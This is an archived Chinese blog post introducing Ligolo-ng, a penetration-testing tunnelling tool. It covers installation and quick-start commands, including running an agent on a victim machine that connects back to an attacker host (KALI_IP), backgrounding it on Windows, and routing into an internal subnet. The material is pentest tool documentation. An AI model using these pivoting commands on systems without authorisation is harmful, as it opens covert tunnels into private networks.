---
title: 隧道代理工具 - Ligolo-ng
author: the0n3
blog_name: the0n3
blog_url: https://the0n3.top/
source_url: https://the0n3.top/posts/proxy-Ligolo-ng
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags: []
summary: 介绍 Ligolo-ng是一款简单、轻量级且快速的工具，它允许渗透测试人员使用tun 接口从反向 TCP/TLS 连接建立隧道（无需 SOCKS） 项目地址：https://github.com/nicocha30/ligolo-ng
  官网文档：https://docs.ligolo.ng/ 优势 使用简单 隧道接口（...
license: 版权归原作者所有
content_hash: sha256:2035211ee560bd5f43f52b4e76d9b07ad87efd0f18d408d7f0124692c49d1f8c
---

> **原文标题**：隧道代理工具 - Ligolo-ng
> **作者 / 博客**：the0n3（[the0n3](https://the0n3.top/)）
> **原文链接**：<https://the0n3.top/posts/proxy-Ligolo-ng>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发布于: 2026-07-16 19:23
· 更新于: 2026-11-23 19:58

## 介绍

![Ligolo-ng](./images/01.webp)

Ligolo-ng是一款简单、轻量级且快速的工具，它允许渗透测试人员使用tun 接口从反向 TCP/TLS 连接建立隧道（无需 SOCKS）

项目地址：<https://github.com/nicocha30/ligolo-ng>

官网文档：<https://docs.ligolo.ng/>

## 优势

- 使用简单
- 隧道接口（不再使用 SOCKS！）
- 支持多种平台（Linux、Windows、macOS）
- 高性能
- 不需要高权限
- 使用 Let's Encrypt 自动配置证书

攻击机（kali）需要有权限创建tun网卡接口，对于靶机来说，ligolo-ng不需要高权限即可运行

## 安装

### 预编译二进制文件

Github Release<https://github.com/nicocha30/ligolo-ng/releases>获取最新预编译版本二进制文件（Windows/Linux/macOS/BSD）

### kali存储库

Ligolo-ng 现在已默认包含在 Kali Linux 中，使用以下命令安装它：

```bash
apt install ligolo-ng
```

## 快速入门

帮助信息

```bash
# -laddr <addr> 监听地址，默认 0.0.0.0:11601
# -selfcert 生成自签名证书
# -certfile <cert> 指定证书文件
# -keyfile <key> 指定密钥文件
# -autocert 使用 Let's Encrypt 自动配置证书
# -config <file> 指定配置文件
./proxy [-laddr <addr>]  [-selfcert] [-certfile <cert> -keyfile <key>] [-autocert] [-config <file>] [-v] [-daemon]
```

攻击机（kali）启动 Ligolo-ng 代理服务器（默认端口 11601）：

```bash
# 攻击机
./proxy -selfcert
```

在目标（受害者）计算机上启动代理（无需任何权限）：

```
# linux
./agent -connect KALI_IP:11601 -ignore-cert
# windows
agent.exe -connect KALI_IP:11601 -ignore-cert
# 放后台运行
start /B "" cmd /c "agent.exe -connect KALI_IP:11601 -ignore-cert"
```

目标机器启动代理后，攻击机会提示收到一个会话

```
INFO[0102] Agent joined. name=nchatelain@nworkstation remote="XX.XX.XX.XX:38000"
```

```bash
# 显示当前会话列表
session
# 选择 agent
session 1
# 提示选择创建接口及要添加的路由，是否开启转发流量等（推荐）
autoroute
# 手动添加路由
route_add 172.16.0.0/24 ligolo
# 启动隧道（开始转发流量）
start
```

## TLS选项

- `-ignore-cert`：Agent 端跳过 TLS 证书校验（配合 `-selfcert` 使用）
- `-autocert`：使用 Let's Encrypt 自动签发证书（需公网 IP、80/443 端口、合法域名）
- `-certfile` / `-keyfile`：使用自定义证书和私钥
- `-selfcert`：自动生成自签名证书（Proxy 端）

分类:
[工具与效率](/categories/%E5%B7%A5%E5%85%B7%E4%B8%8E%E6%95%88%E7%8E%87/)

推荐阅读
